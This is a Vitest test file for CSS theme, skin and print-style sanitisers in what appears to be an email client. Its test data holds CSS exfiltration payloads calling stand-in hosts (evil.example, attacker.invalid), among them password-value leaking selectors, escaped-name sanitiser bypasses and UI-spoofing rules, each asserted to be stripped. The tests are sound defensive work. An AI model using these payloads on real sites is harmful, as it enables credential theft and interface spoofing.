import { describe, it, expect, afterEach } from 'vitest';
import { sanitizePrintThemeCss } from '../print/print-theme';
import {
  readStylesheet,
  sanitizeThemeCSS,
  sanitizeSkinCSS,
  validateThemeSelectors,
  injectThemeCSS,
  removeThemeCSS,
  injectThemeSkinCSS,
  removeThemeSkinCSS,
  validateThemeCSSSafety,
} from '../theme-loader';

const BS = '\\';

describe('theme-loader', () => {
  describe('sanitizeThemeCSS', () => {
    it('passes through safe CSS unchanged', () => {
      const css = ':root { --color-primary: #3b82f6; }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).toBe(css);
      expect(warnings).toHaveLength(0);
    });

    it('strips @import directives', () => {
      const css = '@import url("evil.css");\n:root { --color-primary: red; }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('@import');
      expect(warnings.length).toBeGreaterThan(0);
    });

    it('strips external url() references', () => {
      const css = ':root { background: url("https://evil.com/track.png"); }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('https://evil.com');
      expect(warnings.length).toBeGreaterThan(0);
    });

    it('strips javascript: in CSS', () => {
      const css = ':root { background: javascript:alert(1); }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('javascript:');
      expect(warnings.length).toBeGreaterThan(0);
    });

    it('strips expression()', () => {
      const css = ':root { width: expression(document.body.clientWidth); }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('expression(');
      expect(warnings.length).toBeGreaterThan(0);
    });

    it('strips -moz-binding', () => {
      const css = ':root { -moz-binding: url("evil.xml#xbl"); }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('-moz-binding');
      expect(warnings.length).toBeGreaterThan(0);
    });

    it('strips behavior:', () => {
      const css = ':root { behavior: url(evil.htc); }';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('behavior');
      expect(warnings.length).toBeGreaterThan(0);
    });

  });

  describe('validateThemeSelectors', () => {
    it('accepts :root selector', () => {
      const warnings = validateThemeSelectors(':root { --color-primary: red; }');
      expect(warnings).toHaveLength(0);
    });

    it('accepts .dark selector', () => {
      const warnings = validateThemeSelectors('.dark { --color-primary: blue; }');
      expect(warnings).toHaveLength(0);
    });

    it('accepts @media queries', () => {
      const css = '@media (prefers-color-scheme: dark) { :root { --color-bg: #000; } }';
      const warnings = validateThemeSelectors(css);
      expect(warnings).toHaveLength(0);
    });

    it('accepts @font-face', () => {
      const css = '@font-face { font-family: "Test"; src: local("Test"); }';
      const warnings = validateThemeSelectors(css);
      expect(warnings).toHaveLength(0);
    });

    it('warns about body selector', () => {
      const css = 'body { background: red; }';
      const warnings = validateThemeSelectors(css);
      expect(warnings.length).toBeGreaterThan(0);
      expect(warnings[0]).toContain('body');
    });

    it('warns about class selectors other than .dark', () => {
      const css = '.my-class { color: red; }';
      const warnings = validateThemeSelectors(css);
      expect(warnings.length).toBeGreaterThan(0);
    });
  });

  describe('injectThemeCSS / removeThemeCSS', () => {
    afterEach(() => {
      removeThemeCSS();
    });

    it('injects a style element into head', () => {
      injectThemeCSS(':root { --color-primary: red; }');
      const styleEl = document.getElementById('active-theme');
      expect(styleEl).not.toBeNull();
      expect(styleEl?.tagName).toBe('STYLE');
      expect(styleEl?.textContent).toBe(':root { --color-primary: red; }');
    });

    it('updates existing style element on subsequent call', () => {
      injectThemeCSS(':root { --color-primary: red; }');
      injectThemeCSS(':root { --color-primary: blue; }');
      const styleEls = document.querySelectorAll('#active-theme');
      expect(styleEls).toHaveLength(1);
      expect(styleEls[0].textContent).toBe(':root { --color-primary: blue; }');
    });

    it('removeThemeCSS removes the style element', () => {
      injectThemeCSS(':root { --color-primary: red; }');
      removeThemeCSS();
      const styleEl = document.getElementById('active-theme');
      expect(styleEl).toBeNull();
    });

  });

  describe('injectThemeSkinCSS / removeThemeSkinCSS', () => {
    afterEach(() => {
      removeThemeSkinCSS();
    });

    it('injects a separate <style> tag from the colour block', () => {
      injectThemeCSS(':root { --color-primary: red; }');
      injectThemeSkinCSS('button { padding: 4px; }', 'thunderbird');
      expect(document.getElementById('active-theme')).not.toBeNull();
      expect(document.getElementById('active-theme-skin')).not.toBeNull();
      expect(document.getElementById('active-theme-skin')?.textContent).toContain('button');
    });

    it('sets data-theme-skin on body to the active theme id', () => {
      injectThemeSkinCSS('button { padding: 4px; }', 'my-theme');
      expect(document.body.getAttribute('data-theme-skin')).toBe('my-theme');
    });

    it('removes the skin tag and body attribute on remove', () => {
      injectThemeSkinCSS('button { padding: 4px; }', 'my-theme');
      removeThemeSkinCSS();
      expect(document.getElementById('active-theme-skin')).toBeNull();
      expect(document.body.getAttribute('data-theme-skin')).toBeNull();
    });

  });

  describe('sanitizeSkinCSS', () => {
    it('preserves component-level selectors', () => {
      const css = '[data-tour="email-list"] { font-size: 13px; } button { padding: 4px; }';
      const { css: cleaned, warnings } = sanitizeSkinCSS(css);
      expect(cleaned).toBe(css);
      expect(warnings).toHaveLength(0);
    });

    it('strips dangerous patterns', () => {
      const { css: cleaned, warnings } = sanitizeSkinCSS(
        '@import url("https://x.com/p.css"); button { background: javascript:alert(1); }',
      );
      expect(cleaned).not.toContain('@import');
      expect(cleaned).not.toContain('javascript:');
      expect(warnings.length).toBeGreaterThanOrEqual(2);
    });

    it('strips @charset and @namespace', () => {
      const { css: cleaned, warnings } = sanitizeSkinCSS(
        '@charset "utf-8"; @namespace url(http://www.w3.org/1999/xhtml); button { padding: 4px; }',
      );
      expect(cleaned).not.toContain('@charset');
      expect(cleaned).not.toContain('@namespace');
      expect(cleaned).toContain('button');
      expect(warnings.length).toBeGreaterThanOrEqual(2);
    });
  });

  describe('validateThemeCSSSafety', () => {
    it('accepts valid theme CSS', () => {
      const css = ':root { --color-primary: #3b82f6; --color-background: #fff; }';
      const { valid, errors } = validateThemeCSSSafety(css);
      expect(valid).toBe(true);
      expect(errors).toHaveLength(0);
    });

    it('rejects empty CSS', () => {
      const { valid, errors } = validateThemeCSSSafety('   ');
      expect(valid).toBe(false);
      expect(errors).toContain('Theme CSS is empty');
    });

    it('rejects CSS without color variables', () => {
      const css = ':root { font-size: 16px; }';
      const { valid, errors } = validateThemeCSSSafety(css);
      expect(valid).toBe(false);
      expect(errors.some(e => e.includes('--color-'))).toBe(true);
    });

    it('flags dangerous patterns', () => {
      const css = ':root { --color-primary: red; } @import url("evil.css");';
      const { valid, errors } = validateThemeCSSSafety(css);
      expect(valid).toBe(false);
      expect(errors.some(e => e.includes('disallowed'))).toBe(true);
    });
  });

  describe('sanitizer bypasses', () => {
    const PAYLOADS: Record<string, string> = {
      protocolRelative: ':root{--color-primary:#123} input[type=password][value$="a"]{background-image:url(//evil.example/k?a)}',
      escapedScheme: ':root{--color-primary:#123} body{background:url(' + BS + '68ttps://evil.example/x)}',
      imageSet: ':root{--color-primary:#123} body{background-image:image-set("https://evil.example/x" 1x)}',
      escapedImport: '@' + BS + '69mport url(//evil.example/i.css); :root{--color-primary:#123}',
      escapedUrl: ':root{--color-primary:#123; --x: ' + BS + '75rl(//evil.example/y)}',
      fontFace: ':root{--color-primary:#123} @font-face{font-family:x;src:url(//evil.example/f?A);unicode-range:U+41} body{font-family:x}',
    };

    it.each(Object.entries(PAYLOADS))('%s: nothing reaches evil.example', (_name, css) => {
      const { css: cleaned } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('evil.example');
      expect(sanitizeSkinCSS(css).css).not.toContain('evil.example');
      expect(validateThemeCSSSafety(css).valid).toBe(false);
    });

    it('drops rules for any selector but :root and .dark', () => {
      const css = ':root{--color-primary:#123} [data-testid=sender]::after{content:"Verified sender"} .dark{--color-primary:#456}';
      const { css: cleaned, warnings } = sanitizeThemeCSS(css);
      expect(cleaned).not.toContain('Verified sender');
      expect(cleaned).toContain('--color-primary:#123');
      expect(cleaned).toContain('--color-primary:#456');
      expect(warnings.some((w) => w.includes('[data-testid=sender]'))).toBe(true);
    });

    it('keeps @media, @supports and @keyframes wrappers around allowed rules', () => {
      const css = '@media (prefers-contrast: more){:root{--color-border:#000} body{display:none}} @keyframes pulse{from{opacity:0}to{opacity:1}}';
      const { css: cleaned } = sanitizeThemeCSS(css);
      expect(cleaned).toContain('@media (prefers-contrast: more)');
      expect(cleaned).toContain('--color-border:#000');
      expect(cleaned).not.toContain('display:none');
      expect(cleaned).toContain('@keyframes pulse');
    });

    it('keeps a same-document fragment reference', () => {
      const css = ':root{--color-primary:#123; --mask: url(#fade)}';
      expect(sanitizeThemeCSS(css).css).toContain('url(#fade)');
    });
  });
});

/**
 * A name spelled with a CSS escape (`\75rl(`, `im\61ge(`) is the same function
 * to the browser. The theme, skin and print-theme sanitisers check the sheet
 * as the browser reads it (escapes resolved, comments gone) and keep that
 * reading, so an escaped name is caught whatever else the sheet holds: a
 * plain spelling in another rule or in a comment changes nothing.
 */

const HOST = 'attacker.invalid';

describe('skin.css: an escaped name next to a plain one', () => {
  it.each([
    ['url(), plain one in another rule', '.z { background: url(x); } input[value^="a"] { background: \\75rl(https://attacker.invalid/a); }'],
    ['url(), plain one in a comment', 'input[value^="a"] { background: \\75rl(https://attacker.invalid/a); }\n/* url(x) */'],
    ['url() with a quoted address', '.z { background: url(x); } .a { background: u\\72l("https://attacker.invalid/a"); }'],
    ['url() with a six-digit escape', '.z { background: url(x); } .a { background: \\000075 rl(https://attacker.invalid/a); }'],
    ['image-set()', '.z { background: image-set("x" 1x); } .a { background: image-\\73 et("https://attacker.invalid/a" 1x); }'],
    ['image()', '.z { background: image("x"); } .a { background: im\\61ge("https://attacker.invalid/a"); }'],
    ['src()', '.a { background: \\73rc("https://attacker.invalid/a"); }\n/* src( */'],
    ['@import', '@\\69mport "https://attacker.invalid/a.css";\n.a { color: red; }\n/* @import */'],
    ['an escaped url() next to a plain image()', '.z { background: image("x"); } .a { background: \\75rl(https://attacker.invalid/a); }'],
  ])('%s', (_name, css) => {
    expect(sanitizeSkinCSS(css).css).not.toContain(HOST);
  });

  it('control: an escaped name alone is still refused', () => {
    expect(sanitizeSkinCSS('.a { background: \\75rl(https://attacker.invalid/a); }').css).not.toContain(HOST);
    expect(sanitizeSkinCSS('.a { background: im\\61ge("https://attacker.invalid/a"); }').css).not.toContain(HOST);
  });

  it('control: escapes in selectors (Tailwind class names) keep a skin whole', () => {
    const css = '.w-1\\/2 { color: red; } .md\\:flex { color: blue; }';
    expect(sanitizeSkinCSS(css).css).toBe(css);
    // Also next to a removed function: the rest of the skin stays.
    const mixed = sanitizeSkinCSS('.w-1\\/2 { color: red; } .z { background: url(x); }').css;
    expect(mixed).toContain('.w-1\\/2 { color: red; }');
    expect(mixed).not.toMatch(/url\(/);
  });
});

describe('theme.css and what a plugin returns from onThemeBeforeApply: the same', () => {
  it.each([
    ['url()', ':root { background: \\75rl(https://attacker.invalid/a); } .dark { background: url(x); }'],
    ['url(), plain one in a comment', ':root { --a: 1; background: \\75rl(https://attacker.invalid/a); }\n/* url(x) */'],
    ['image-set()', ':root { background: image-\\73 et("https://attacker.invalid/a" 1x); } .dark { background: image-set("x" 1x); }'],
  ])('%s', (_name, css) => {
    expect(sanitizeThemeCSS(css).css).not.toContain(HOST);
  });
});

describe('a plugin print theme: the same', () => {
  it('url()', () => {
    const out = sanitizePrintThemeCss('.z { background: url(x); } .pr-title { background: \\75rl(https://attacker.invalid/a); }').css;
    expect(out).not.toContain(HOST);
  });
});

describe('the sheet as the browser reads it', () => {
  it.each([
    ['an escaped property name', '.a { -moz-bind\\69ng: url(x); } .b { b\\65havior: x; }'],
    ['an escaped scheme in a string', '.a { --x: "java\\73 cript:alert(1)"; }'],
    ['an escaped at-rule', '@n\\61mespace x "https://attacker.invalid/ns"; .a { color: red; }'],
    ['an escaped url with a hex escape and a space in the address', '.a { background: url(\\68 ttps://attacker.invalid/a); }'],
    ['an escape in a quoted url', '.a { background: url("\\68 ttps://attacker.invalid/a"); }'],
  ])('%s is caught', (_name, css) => {
    const out = sanitizeSkinCSS(css).css;
    expect(out).not.toContain(HOST);
    expect(out).not.toMatch(/javascript:|-moz-binding|behavior|@namespace|url\(/i);
  });

  it.each([
    ['an unterminated comment', '.a { color: red; } /* url(x)'],
    ['an unterminated string', '.a { content: "abc; }'],
    ['a line break in a string', '.a { content: "a\nb"; }'],
    ['a space inside an unquoted url', '.a { background: url(https://attacker.invalid/a b); }'],
    ['a quote inside an unquoted url', '.a { background: url(https://attacker.invalid/a"b); }'],
    ['a backslash before a line break', '.a { color: re\\\nd; }'],
    ['a backslash at the end', '.a { color: red; }\\'],
    ['an escape of NUL', '.a { content: "\\0"; }'],
    ['an escape past the last code point', '.a { content: "\\110000"; }'],
    ['a NUL', '.a { color: red; }\0'],
  ])('a sheet with %s is refused', (_name, css) => {
    const skin = sanitizeSkinCSS(css);
    expect(skin.css).toBe('');
    expect(skin.warnings.join()).toMatch(/could not be read cleanly/);
    expect(sanitizeThemeCSS(`:root { --color-primary: #123; } ${css}`).css).toBe('');
    expect(validateThemeCSSSafety(`:root { --color-primary: #123; } ${css}`).valid).toBe(false);
  });

  it('keeps a sheet without escapes exactly as written', () => {
    const bolt = 'body[data-theme-skin="bolt"] [data-tour="email-list"] .bg-selection\\/60 {\n  background: color-mix(in oklab, var(--color-primary) 18%, transparent);\n}\n';
    expect(sanitizeSkinCSS(bolt).css).toBe(bolt);
    const plain = '/* Bolt */\n.toolbar { border-bottom: 1px solid #ccc; }\n@media (max-width: 640px) { .toolbar { padding: 0 4px; } }\n';
    expect(sanitizeSkinCSS(plain).css).toBe('\n.toolbar { border-bottom: 1px solid #ccc; }\n@media (max-width: 640px) { .toolbar { padding: 0 4px; } }\n');
  });

  it('writes escapes back only where a character cannot stand plainly, and reads its own output the same', () => {
    const css = '.\\32xl\\:p-4 { color: r\\65 d; content: "\\41 \\"b"; } #\\31 23 { width: 1\\65 3px; } .\\-x { color: blue; }';
    const out = sanitizeSkinCSS(css).css;
    expect(out).toBe('.\\32 xl\\:p-4 { color: red; content: "A\\"b"; } #\\31 23 { width: 1\\65 3px; } .-x { color: blue; }');
    expect(readStylesheet(out)!.text).toBe(out);
  });

  it('keeps two names apart where a comment separated them', () => {
    const out = sanitizeSkinCSS('.a { background: u/**/rl(x); }').css;
    expect(out).toBe('.a { background: u/**/rl(x); }');
    expect(out).not.toMatch(/url\(/);
  });
});

/**
 * Rules stay in the place a sheet is held to.
 *
 * theme.css (and what a plugin returns from onThemeBeforeApply) may only hold
 * rules for `:root` and `.dark`; a plugin's print style only rules inside
 * `[data-print-theme]`. A browser ends a string at a line break and pairs
 * every bracket; a filter that reads a string as running on to the next
 * quote, or takes comment markers inside a string for a comment, sees other
 * rules than the browser builds. So the filters take the rules from the
 * sheet's tokens, and a sheet with an unterminated string, comment or block
 * is refused whole.
 *
 * The check in the first describes is a reader of its own that ends a string
 * at a line break, as a browser does.
 */


/** Top-level rules of a sheet, read with a line break ending a string, as a browser does. */
function topLevelPreludes(css: string): string[] {
  const out: string[] = [];
  let depth = 0;
  let prelude = '';
  for (let i = 0; i < css.length; i++) {
    const c = css[i];
    if (c === BS) { prelude += c + (css[i + 1] ?? ''); i++; continue; }
    if (c === '"' || c === "'") {
      let j = i + 1;
      while (j < css.length && css[j] !== c && css[j] !== '\n') { if (css[j] === BS) j++; j++; }
      // An unterminated string ends before the line break.
      const end = css[j] === c ? j : j - 1;
      if (depth === 0) prelude += css.slice(i, end + 1);
      i = end;
      continue;
    }
    if (c === '{') { if (depth === 0) out.push(prelude.trim()); depth++; prelude = ''; continue; }
    if (c === '}') { depth = Math.max(0, depth - 1); prelude = ''; continue; }
    if (c === ';' && depth === 0) { prelude = ''; continue; }
    if (depth === 0) prelude += c;
  }
  return out;
}

/** The selectors of a list: divided at commas that are not escaped, not in a string and not inside brackets. */
function selectorsOf(prelude: string): string[] {
  const out = [''];
  let depth = 0;
  for (let i = 0; i < prelude.length; i++) {
    const c = prelude[i];
    if (c === BS) { out[out.length - 1] += c + (prelude[i + 1] ?? ''); i++; continue; }
    if (c === '"' || c === "'") {
      let j = i + 1;
      while (j < prelude.length && prelude[j] !== c) { if (prelude[j] === BS) j++; j++; }
      out[out.length - 1] += prelude.slice(i, j + 1);
      i = j;
      continue;
    }
    if (c === '(' || c === '[') depth++;
    if (c === ')' || c === ']') depth--;
    if (c === ',' && depth === 0) out.push('');
    else out[out.length - 1] += c;
  }
  return out.map((s) => s.trim());
}

const THEME_CASES: Record<string, string> = {
  'comment markers inside two strings of an @font-face rule':
    `@font-face{font-family:"/*";a:'*/'\n}\ninput[value^="a"]{display:none}\n:root{--color-x:"}"}`,
  'the same inside @keyframes':
    `@keyframes k{from{content:"/*";a:'*/'\n}}\n[role="alert"]{display:none}\n:root{--color-x:"}}"}`,
  'the same with the markers written as escapes':
    `@font-face{font-family:"${BS}2f*";a:'*${BS}2f'\n}\nhtml::after{content:"x";position:fixed;inset:0}\n:root{--color-x:"}"}`,
  'a removed url( that takes a closing quote along':
    `@font-face{font-family:"url(" "'";a:'z;'\n}\ninput[value^="a"]{display:none}\n:root{--color-x:"}"}`,
  'comment markers inside strings of two :root rules':
    `:root{--color-a:"/*"}\ninput[value^="a"]{display:none}\n:root{--color-b:"*/"}`,
  'a string left open at a line break':
    `:root{--color-a:"\n}\ninput[value^="a"]{display:none}\n:root{--color-b:"}"}`,
  'a block left open':
    `:root{--color-a:1}\n@media screen{:root{--color-b:2}\ninput[value^="a"]{display:none}`,
  'a parenthesis left open across rules':
    `:root{--color-a:(}\ninput[value^="a"]{display:none}\n:root{--color-b:)}`,
  'a closing brace nothing opened':
    `}\ninput[value^="a"]{display:none}\n:root{--color-a:1}`,
  'a rule nested in :root':
    `:root{--color-a:1;& input{display:none}}`,
  'an escaped brace in a selector':
    `:root${BS}{--color-a:1}\ninput{display:none}\n:root{--color-b:2}`,
  'a statement in front of a rule for something else':
    `@charset "x"; input[value^="a"]{display:none}`,
  'rules for something else inside @media and @supports':
    `@media screen{html{display:none}@supports (display:grid){[role="alert"]{display:none}}}`,
};

const PRINT_CASES: Record<string, string> = {
  'comment markers written as escapes, inside @media':
    `@media print { a "${BS}2f*" '*${BS}2f'\n} html { color: red } .y { content: '${BS}2f*' "*${BS}2f" } }`,
  'the same reaching the app around the printout':
    `@media screen { a "${BS}2f*" '*${BS}2f'\n} [role="alert"], .external-label { display: none } .y { content: '${BS}2f*' "*${BS}2f" } }`,
  'comment markers inside strings of two rules':
    `h1::after { content: "/*" } html { color: red } h2::after { content: "*/" }`,
  'a selector list after an escaped bracket':
    `.a${BS}[ , html { color: red }`,
  'a selector list after an escaped parenthesis':
    `.a${BS}( , [role="alert"] { display: none }`,
  'an escaped comma, then a real one':
    `.a${BS}, b, html { color: red }`,
  'a block left open':
    `h1 { color: red } @media print { html { color: red }`,
  'a string left open at a line break':
    `h1 { content: "\n} html { color: red } h2 { content: "}" }`,
  'a "<" taken out of an escape in front of a brace':
    `.a${BS}<{ color: blue } html { color: red }`,
  'a sibling of the printout':
    `html ~ * { display: none } body + div { display: none } ~ div { display: none }`,
};

describe('theme.css: only :root and .dark', () => {
  it.each(Object.entries(THEME_CASES))('%s', (_name, css) => {
    const out = sanitizeThemeCSS(css).css;
    const rules = topLevelPreludes(out).filter((p) => !p.startsWith('@'));
    expect(rules.filter((p) => !p.split(',').every((s) => [':root', '.dark'].includes(s.trim())))).toEqual([]);
    // Nothing for another selector anywhere in it, a nested block included.
    expect(out).not.toMatch(/input|html|role=|display:none/);
  });

  it('control: an honest theme keeps its rules', () => {
    const css = ':root{--color-primary:#123456;--font:"Inter", sans-serif}\n.dark{--color-primary:#abcdef}\n@font-face{font-family:"X";src:local("Arial")}';
    const out = sanitizeThemeCSS(css).css;
    expect(topLevelPreludes(out)).toEqual([':root', '.dark', '@font-face']);
  });
});

describe('a plugin print style: only inside [data-print-theme]', () => {
  it.each(Object.entries(PRINT_CASES))('%s', (_name, css) => {
    const out = sanitizePrintThemeCss(css).css;
    const rules = [
      ...topLevelPreludes(out).filter((p) => !p.startsWith('@')),
      // The rules inside an @media block count as well.
      ...[...out.matchAll(/@media[^{]*\{([\s\S]*)\}\s*$/g)].flatMap((m) => topLevelPreludes(m[1])),
    ];
    expect(rules.filter((p) => !p.startsWith('[data-print-theme]'))).toEqual([]);
    // Every selector of a list is inside the scope, not only the first.
    for (const prelude of rules) {
      expect(selectorsOf(prelude).filter((s) => !s.startsWith('[data-print-theme]'))).toEqual([]);
    }
    expect(out).not.toMatch(/\[data-print-theme\]\s*[~+]/);
  });

  it('control: an honest print style is scoped and kept', () => {
    const out = sanitizePrintThemeCss('h1 { font-family: "Georgia", serif }\n@media print { .meta { color: #333 } }').css;
    expect(out).toContain('[data-print-theme] h1 {');
    expect(out).toContain('[data-print-theme] .meta {');
  });
});

describe('what a sanitiser returns still reads cleanly', () => {
  it.each([
    ...Object.entries(THEME_CASES).map(([name, css]) => [`theme: ${name}`, () => sanitizeThemeCSS(css).css] as const),
    ...Object.entries(PRINT_CASES).map(([name, css]) => [`print: ${name}`, () => sanitizePrintThemeCss(css).css] as const),
    ...Object.entries({ ...THEME_CASES, ...PRINT_CASES }).map(([name, css]) => [`skin: ${name}`, () => sanitizeSkinCSS(css).css] as const),
  ])('%s', (_name, run) => {
    const out = run();
    expect(out === '' || readStylesheet(out) !== null).toBe(true);
  });
});

describe('a sheet with an unterminated string, comment or block is refused whole', () => {
  const UNTERMINATED: Record<string, string> = {
    'a string that ends at a line break': `:root{--color-a:"x\n}`,
    'a string that never ends': `:root{--color-a:1}\n.dark{--color-b:"x`,
    'a comment that never ends': `:root{--color-a:1} /* todo`,
    'a block that never ends': `:root{--color-a:1}\n.dark{--color-b:2`,
    'a parenthesis that never closes': `:root{--color-a:calc(1px + 2px}`,
    'a bracket closed by another kind': `:root{--color-a:(1]}`,
    'a closing brace nothing opened': `:root{--color-a:1}}`,
  };

  it.each(Object.entries(UNTERMINATED))('%s', (_name, css) => {
    for (const sanitised of [sanitizeThemeCSS(css), sanitizeSkinCSS(css), sanitizePrintThemeCss(css)]) {
      expect(sanitised.css).toBe('');
      expect(sanitised.warnings.join(' ')).toMatch(/could not be read cleanly/);
    }
    expect(validateThemeCSSSafety(css).valid).toBe(false);
    expect(readStylesheet(css)).toBeNull();
  });

  it('control: brackets, braces and quotes inside a string or a comment are no brackets', () => {
    const css = ':root{--color-a:"}{)(][";--color-b:\'/* "\'} /* } " */ .dark{--color-c:calc((1px + 2px) * 2)}';
    expect(sanitizeThemeCSS(css).css).toBe(':root {--color-a:"}{)(][";--color-b:\'/* "\'}\n.dark {--color-c:calc((1px + 2px) * 2)}');
    expect(sanitizeSkinCSS(css).warnings).toEqual([]);
  });
});

describe('what the filters keep, read from tokens', () => {
  it('theme.css: comment markers inside strings stay strings, and the rule between them goes', () => {
    const out = sanitizeThemeCSS(':root{--color-a:"/*"}\ninput{display:none}\n.dark{--color-b:"*/"}');
    expect(out.css).toBe(':root {--color-a:"/*"}\n.dark {--color-b:"*/"}');
    expect(out.warnings).toEqual(['Removed rule for "input" - themes only set :root and .dark variables']);
  });

  it('theme.css: a selector is compared as the browser reads it', () => {
    // `.d\61rk` is `.dark`; `\3a root` is an element called ":root", which is no `:root`.
    const out = sanitizeThemeCSS(`.d${BS}61rk{--color-a:1}\n${BS}3a root{--color-b:2}\n:ro${BS}6ft{--color-c:3}\n:root/* x */{--color-d:4}`);
    expect(out.css).toBe('.dark {--color-a:1}\n:root {--color-c:3}\n:root {--color-d:4}');
  });

  it('theme.css: a statement in front of a rule costs only itself', () => {
    const out = sanitizeThemeCSS('@import "x.css"; :root{--color-a:1}');
    expect(out.css).toBe(':root {--color-a:1}');
  });

  it('theme.css: @media and @supports keep their :root and .dark rules only', () => {
    const out = sanitizeThemeCSS('@media (prefers-contrast: more){:root{--color-a:1}input{display:none}@supports (color: red){.dark{--color-b:2}html{display:none}}}');
    expect(out.css).toBe('@media (prefers-contrast: more) {:root {--color-a:1}\n@supports (color: red) {.dark {--color-b:2}}}');
  });

  it('theme.css: what it returns comes back the same from a second pass', () => {
    const css = ':root{--color-a:"/*";--font:"Inter", sans-serif}\n@font-face{font-family:"X";src:local("Arial")}\n@media screen{.dark{--color-b:"*/"}}';
    const once = sanitizeThemeCSS(css).css;
    expect(sanitizeThemeCSS(once).css).toBe(once);
    expect(validateThemeCSSSafety(css).errors).toEqual([]);
  });

  it('a print style: every selector of a list is moved inside the scope', () => {
    expect(sanitizePrintThemeCss(`.a${BS}[ , html { color: red }`).css).toBe(`[data-print-theme] .a${BS}[, [data-print-theme] { color: red }`);
    expect(sanitizePrintThemeCss('a[title="x, html"], :is(b, i) u { color: red }').css)
      .toBe('[data-print-theme] a[title="x, html"], [data-print-theme] :is(b, i) u { color: red }');
  });

  it('a print style: comment markers inside strings stay strings, and each rule is scoped', () => {
    expect(sanitizePrintThemeCss('h1::after { content: "/*" } html { color: red } h2::after { content: "*/" }').css)
      .toBe('[data-print-theme] h1::after { content: "/*" }\n[data-print-theme] { color: red }\n[data-print-theme] h2::after { content: "*/" }');
  });

  it('a print style: a sibling combinator counts outside parentheses only', () => {
    const out = sanitizePrintThemeCss('html ~ * { color: red } .a:has(~ .b) { color: blue } li:nth-child(2n+1) { color: green }');
    expect(out.css).toBe('[data-print-theme] .a:has(~ .b) { color: blue }\n[data-print-theme] li:nth-child(2n+1) { color: green }');
  });

  it('a print style: the page margin and a comment are read as before', () => {
    const out = sanitizePrintThemeCss('/* letterhead */ h1 { color: red } @page { margin: 20mm 15mm }');
    expect(out).toMatchObject({ css: '[data-print-theme] h1 { color: red }', pageMargin: '20mm 15mm', warnings: [] });
  });
});

/**
 * An address written without quotes goes with its whole `url()`, and the
 * sheet around it stays. Such an address may hold a `;` (every data: address
 * does), a `{` or a `}`; cut off at one of them, the rest of it would be left
 * behind with a closing bracket nothing opened, and a sheet whose brackets
 * don't pair up is refused whole.
 */

const DATA = 'data:image/png;base64,iVBORw0KGgo=';
const URL_WARNING = expect.stringContaining('removed disallowed pattern: url');

describe('a skin with an unquoted address keeps its other rules', () => {
  it.each([
    ['a data: address', `.a{background:url(${DATA})}.b{color:red}`, '.a{background:/* [removed] */}.b{color:red}'],
    ['the same with spaces inside the brackets', `.a{background:url( ${DATA} );color:blue}.b{color:red}`, '.a{background:/* [removed] */;color:blue}.b{color:red}'],
    ['an address with braces', '.a{background:url(a{b}c)}.b{color:red}', '.a{background:/* [removed] */}.b{color:red}'],
    ['an address with an escaped bracket', '.a{background:url(a\\)b;c)}.b{color:red}', '.a{background:/* [removed] */}.b{color:red}'],
    ['two of them in one value', `.a{background:url(${DATA}),url(x;y)}.b{color:red}`, '.a{background:/* [removed] */,/* [removed] */}.b{color:red}'],
    ['inside image-set()', '.a{background:image-set(url(a;1.png) 1x, url(b;2.png) 2x)}.b{color:red}', '.a{background:/* [removed] */}.b{color:red}'],
    ['in @font-face', `@font-face{font-family:"X";src:url(${DATA}) format("woff2")}.b{color:red}`, '@font-face{font-family:"X";src:/* [removed] */ format("woff2")}.b{color:red}'],
    ['a space between the name and the bracket', '.a{background:url (a;b)}.b{color:red}', '.a{background:/* [removed] */}.b{color:red}'],
  ])('%s', (_name, css, expected) => {
    const out = sanitizeSkinCSS(css);
    expect(out.css).toBe(expected);
    expect(out.warnings).toEqual(expect.arrayContaining([URL_WARNING]));
    expect(out.warnings.join(' ')).not.toMatch(/could not be read cleanly/);
    expect(readStylesheet(out.css)).not.toBeNull();
    expect(out.css).not.toMatch(/base64|png/);
  });

  it('control: a quoted address and a fragment come back as before', () => {
    expect(sanitizeSkinCSS(`.a{background:url("${DATA}")}.b{color:red}`).css).toBe('.a{background:/* [removed] */}.b{color:red}');
    expect(sanitizeSkinCSS('.a{filter:url(#blur)}.b{color:red}').css).toBe('.a{filter:url(#blur)}.b{color:red}');
  });
});

describe('theme.css and a print style with an unquoted address', () => {
  it('theme.css keeps the rule and its other variables', () => {
    const out = sanitizeThemeCSS(`:root{--color-a:#123;--logo:url(${DATA});--color-b:#456}\n.dark{--color-a:#000}`);
    expect(out.css).toBe(':root {--color-a:#123;--logo:/**/;--color-b:#456}\n.dark {--color-a:#000}');
    expect(out.warnings).toEqual([URL_WARNING]);
  });

  it('a print style keeps its rules, and the page margin', () => {
    const out = sanitizePrintThemeCss(`.pr-letterhead-header{background:url(${DATA});color:#333}h1{font-size:14pt}@page{margin:20mm}`);
    expect(out.css).toBe('[data-print-theme] .pr-letterhead-header {background:/**/;color:#333}\n[data-print-theme] h1 {font-size:14pt}');
    expect(out.pageMargin).toBe('20mm');
    expect(out.warnings).toEqual([URL_WARNING]);
  });
});

/**
 * What the style sanitisers return means the same as what was written.
 *
 * The sanitisers check a sheet with its escapes resolved and write every
 * token back. A selector or a value that is only valid in its escaped form
 * has to come back escaped: an id that starts with a digit (`#\31 st` selects
 * id="1st"; `#1st` is a hash but no identifier, so no browser takes it as an
 * id selector and the whole rule is dropped), a class with a `/` or a `:` in
 * it, a quote or a line break in a string.
 *
 * The selector cases are also put to the page's own selector engine: the
 * selector that comes back has to match the element the written one matches.
 */

const NL = '\n';

describe('an id selector keeps its escape', () => {
  it.each([
    ['#\\31 st{color:red}'],
    ['#\\000031st{color:red}'],
    ['#\\34 2{color:red}'],
    ['#-\\31 a{color:red}'],
  ])('%s', (css) => {
    const out = sanitizeSkinCSS(css).css;
    // After `#` an id is an identifier: no digit first, and no hyphen followed by a digit.
    expect(out).not.toMatch(/#-?[0-9]/);
    expect(out).toContain('{color:red}');
    // A print style goes through the same rewrite.
    expect(sanitizePrintThemeCss(css).css).not.toMatch(/#-?[0-9]/);
  });

